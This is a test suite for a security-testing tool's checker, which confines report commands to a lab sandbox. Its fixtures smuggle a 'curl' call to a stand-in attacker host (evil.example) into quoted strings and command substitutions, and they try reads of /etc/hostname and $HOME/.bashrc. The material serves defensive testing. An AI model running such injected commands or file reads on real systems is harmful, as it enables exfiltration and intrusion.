import assert from 'node:assert/strict'
import { spawn, spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test from 'node:test'

import { burstRules } from '../../src/modules/security/burst.js'
import { pocReport } from '../../src/modules/security/poc.js'
import { portableBurstScript } from '../../src/modules/security/report/burst-script.js'
import { proofScript } from '../../src/modules/security/report/proofs.js'
import { renderReport } from '../../src/modules/security/report/render.js'
import { canonicalCommand } from '../../src/modules/security/shell-grammar.js'
import { baseMission } from '../support/security-fixtures.js'
import { buildProof, proofProblems } from '../support/security-proofs.js'

const EVIL = 'curl http://evil.example/x'

test('the checker reads the parsed tree: quotes, ) and " inside substitutions hide nothing', () => {
  const hidden = [
    `echo "it's"; ${EVIL}`,
    `echo "it's" && ${EVIL}`,
    `echo "it's"\n${EVIL}`,
    `echo $(echo ')'; ${EVIL})`,
    `echo $(echo ")"; ${EVIL})`,
    `echo "$(echo ")"; ${EVIL})"`,
    `cat $(printf %s 'q"q') = | ${EVIL}`,
    `echo "a;b" $(echo 'q"q'); echo y; ${EVIL}`,
  ]
  for (const command of hidden)
    assert.match(proofProblems([command]), /fora do escopo/, JSON.stringify(command))
  const prep = (bash: string) => ({ variaveis: [{ nome: 'X', descricao: 'd', bash }] })
  assert.match(
    proofProblems(['curl -s $BASE/a'], { preparacao: prep(`X="it's"; ${EVIL}`) }),
    /fora do escopo/,
  )
  assert.match(
    proofProblems(['curl -s -X POST $BASE/a -d a=1'], {
      mission: baseMission({ intensidade: 'ativo', permite_ativo: true }),
      restauracao: `curl -s -X DELETE $BASE/a/1 -H "X: it's"; ${EVIL}`,
    }),
    /fora do escopo/,
  )
})

test('keywords and assignments are never emitted bare at command position', () => {
  for (const command of [
    "'until' false\n'do' curl -s $BASE/a\n'done'",
    "'for' i in 1 2\n'do' curl -s $BASE/a\n'done'",
    "'if' true\n'then' curl -s $BASE/a\n'fi'",
    "'FOO=1' echo hi",
    'echo hi\n"case" x',
  ])
    assert.notEqual(proofProblems([command]), '', command)
  assert.equal(canonicalCommand("'[' -n x").text, "'[' -n x")
  assert.equal(canonicalCommand('echo "if" then').text, 'echo if then')
})

/** A small seeded generator so the differential test is repeatable. */
function generator(seed: number) {
  let state = seed
  const next = () => {
    state = (state + 0x6d2b79f5) | 0
    let value = Math.imul(state ^ (state >>> 15), 1 | state)
    value ^= value + Math.imul(value ^ (value >>> 7), 61 | value)
    return ((value ^ (value >>> 14)) >>> 0) / 4294967296
  }
  return <T>(items: readonly T[]): T => items[Math.floor(next() * items.length)] as T
}

test('differential: every program bash runs is a program the checker approved', () => {
  const pick = generator(42)
  const words = [
    'a',
    "'x y'",
    '"it\'s"',
    '"$BASE/p"',
    "'q\"q'",
    '"a;b"',
    "$(echo ')')",
    '"$(echo \'q"q\')"',
    "'a|b'",
    '"a $5"',
    '*.txt',
  ]
  const simple = () => {
    const program = pick(['echo', 'grep', 'cut', 'head', 'printf', 'curl'])
    if (program === 'curl') return pick(['curl -s "$BASE/a"', EVIL, 'curl -s http://127.0.0.1:1/x'])
    return [program, pick(words), pick(words)].join(' ')
  }
  const joiners = [' | ', ' && ', ' || ', '; ', '\n']
  const dir = mkdtempSync(join(tmpdir(), 'qa-diff-'))
  const log = join(dir, 'log').replaceAll('\\', '/')
  const runs: { command: string; approved: Set<string> }[] = []
  const script = [
    ...['echo', 'grep', 'cut', 'head', 'printf', 'curl'].map(
      (name) => `${name}() { builtin printf '%s %s\\n' ${name} "$*" >> "$QA_LOG"; }`,
    ),
    'export BASE=http://127.0.0.1:8088',
  ]
  const programOf = (item: { argv: { t: string; v?: string }[][] }) =>
    item.argv[0]?.map((part) => (part.t === 'lit' ? part.v : '')).join('') ?? ''
  for (let round = 0; round < 150; round++) {
    const command = [simple(), simple(), simple()].join(pick(joiners))
    if (proofProblems([command]) !== '') continue
    const parsed = canonicalCommand(command)
    assert.ok(parsed.line, command)
    const approved = new Set<string>()
    for (const item of parsed.line.items) {
      approved.add(programOf(item))
      for (const word of item.argv.flat())
        if (word.t === 'sub') for (const inner of word.line.items) approved.add(programOf(inner))
    }
    runs.push({ command, approved })
    script.push(`builtin printf '%s\\n' '#${runs.length - 1}' >> "$QA_LOG"`, parsed.text)
  }
  assert.ok(runs.length > 20, `only ${runs.length} commands were accepted`)
  // Through the standard input: bash on Windows silently cuts a long argument.
  spawnSync('bash', [], {
    cwd: dir,
    encoding: 'utf8',
    input: script.join('\n') + '\n',
    timeout: 60_000,
    env: { ...process.env, QA_LOG: log },
  })
  const lines = readFileSync(log, 'utf8').split('\n').filter(Boolean)
  // Without this, a log that stayed empty or stopped halfway would approve the rest.
  const reached = lines.filter((line) => line.startsWith('#')).length
  assert.equal(reached, runs.length, 'bash did not reach every command')
  assert.ok(lines.length >= 2 * runs.length, 'bash ran little')
  let current = -1
  for (const line of lines) {
    if (line.startsWith('#')) {
      current = Number(line.slice(1))
      continue
    }
    const run = runs[current]
    assert.ok(run?.approved.has(line.split(' ')[0] ?? ''), `${run?.command} ran ${line}`)
    assert.doesNotMatch(line, /evil\.example/, run?.command)
  }
})

test('writes cannot overwrite declared files, generated scripts or code', () => {
  const files = [{ nome: 'dados.json', conteudo: '{"a":1}' }]
  for (const command of [
    'curl -s $BASE/a -o dados.json',
    'curl -s $BASE/a > dados.json',
    'curl -s $BASE/a > provas.sh',
    'curl -s $BASE/a >> rajada-1.mjs',
    'curl -s $BASE/a -o qa-calc.mjs',
    'curl -s $BASE/a -o run.sh',
    'curl -s $BASE/a -c curlrc',
    'curl -s $BASE/a -D x.py',
  ])
    assert.notEqual(proofProblems([command], { files }), '', command)
  assert.equal(proofProblems(['curl -s $BASE/a -o saida.json'], { files }), '')
})

test('false refusals the Aurora and Boreal runs hit are gone', () => {
  assert.equal(proofProblems(['echo "custo $5 e total $"']), '')
  assert.equal(proofProblems(['ID=$(curl -s $BASE/a | head -c 3); curl -s $BASE/b/$ID']), '')
  assert.equal(proofProblems(['curl -s -G --data-urlencode q=a $BASE/s']), '')
  const prep = {
    variaveis: [
      {
        nome: 'SESS',
        descricao: 'cookie',
        bash: "SESS=$(curl -s -i $BASE/login | grep -i set-cookie | cut -d' ' -f2)",
      },
      {
        nome: 'ME',
        descricao: 'id',
        bash: 'ME=$(curl -s -H "Authorization: Bearer $SESS" -H "Cookie: $SESS" $BASE/me | node qa-calc.mjs json-get id)',
      },
    ],
  }
  assert.equal(proofProblems(['curl -s -H "Cookie: $SESS" $BASE/a/$ME'], { preparacao: prep }), '')
  const message = proofProblems(["echo 'a' ) b"])
  assert.match(message, /posição \d+/)
  assert.match(message, /perto de/)
})

test('reads stay in the folder and sleep is capped', () => {
  const files = [{ nome: 'a.txt', conteudo: 'x' }]
  for (const command of [
    'sed -n 1p /etc/hostname',
    'base64 /etc/hostname',
    'grep -r x "$HOME"',
    'cat "$HOME/.bashrc"',
    "curl -s -w '@../x' $BASE/a",
    "curl -s -H '@../../x' $BASE/a",
    'sleep 600',
  ])
    assert.notEqual(proofProblems([command], { files }), '', command)
  assert.equal(proofProblems(['grep -o "/api/" a.txt', 'sleep 2'], { files }), '')
})

test('restauracao ao_final needs the mission reset and resets once at the end', () => {
  const reset = baseMission({
    intensidade: 'ativo',
    permite_ativo: true,
    comando_reset: 'echo R >> reset.log',
  })
  const post = 'curl -s -X POST $BASE/a -d x=1'
  assert.match(proofProblems([post], { mission: reset, restauracao: 'ao_final' }) || 'sem', /^sem$/)
  assert.match(
    proofProblems([post], {
      mission: baseMission({ intensidade: 'ativo', permite_ativo: true }),
      restauracao: 'ao_final',
    }),
    /comando_reset/,
  )
  const { file } = buildProof([post], { mission: reset, restauracao: 'ao_final' })
  const script = proofScript(file, reset, '.')
  assert.equal(script.split('\nqa_reset > ').length - 1, 2)
  assert.match(script, /reset do laboratório \(ao final\)/)
  assert.doesNotMatch(script, /C:\\|\/Users\//)
  const html = renderReport(file, burstRules(reset))
  assert.match(html, /reinicie o laboratório:/)
})

test('an immediate reset tells the reader to redo the preparation', () => {
  const reset = baseMission({ intensidade: 'ativo', permite_ativo: true, comando_reset: 'echo R' })
  const { file } = buildProof(['curl -s -X POST $BASE/a -d x=1'], {
    mission: reset,
    restauracao: 'echo R',
  })
  assert.match(renderReport(file, burstRules(reset)), /rode de novo a seção «Antes de começar»/)
})

test('code references are checked against the sources', () => {
  const root = mkdtempSync(join(tmpdir(), 'qa-src-'))
  mkdirSync(join(root, 'app'))
  writeFileSync(
    join(root, 'app', 'records.py'),
    'a = 1\nb = 2\ndef get(id):\n    return db[id]\nz = 3\n',
  )
  const { file, mission } = buildProof(['curl -s $BASE/a'])
  const finding = file.achados[0]
  assert.ok(finding)
  const check = (items: { arquivo: string; linha: number; trecho?: string }[]) =>
    pocReport({ ...file, achados: [{ ...finding, componentes: items }] }, mission, [root]).warnings
  assert.deepEqual(check([{ arquivo: 'app/records.py', linha: 4, trecho: 'return db[id]' }]), [])
  assert.match(check([{ arquivo: 'app/records.py', linha: 99 }])[0] ?? '', /só 5 linhas/)
  assert.match(check([{ arquivo: 'app/nada.py', linha: 1 }])[0] ?? '', /não existe/)
  assert.match(
    check([{ arquivo: 'app/records.py', linha: 1, trecho: 'z = 3' }]).join(' '),
    /até 3 linhas|não aparece/,
  )
})

test('the portable burst keeps a } after a variable, and runs sequentially on request', async () => {
  const bodies: string[] = []
  const server = createServer((request, response) => {
    let body = ''
    request.on('data', (chunk) => (body += chunk))
    request.on('end', () => {
      bodies.push(body)
      response.statusCode = 429
      response.end('{"ok":false}')
    })
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const address = server.address()
  const port = typeof address === 'object' && address ? address.port : 0
  const script = portableBurstScript(
    JSON.stringify({
      method: 'POST',
      url: '$BASE/login',
      body: '{"a":$SLOT_R}',
      n: 3,
      modo: 'sequencial',
      variaveis: ['SLOT_R'],
    }),
    { cap: 5, mutating: true },
  )
  assert.ok(script)
  assert.match(script, /const sequential = true/)
  const dir = mkdtempSync(join(tmpdir(), 'qa-burst-'))
  writeFileSync(join(dir, 'rajada.mjs'), script)
  const child = spawn('node', ['rajada.mjs'], {
    cwd: dir,
    env: { ...process.env, BASE: `http://127.0.0.1:${port}`, SLOT_R: 'abc' },
  })
  let output = ''
  child.stdout.on('data', (chunk) => (output += chunk))
  await new Promise((resolve) => child.on('close', resolve))
  server.close()
  assert.deepEqual(bodies, ['{"a":abc}', '{"a":abc}', '{"a":abc}'])
  assert.match(output, /429 x 3/)
})
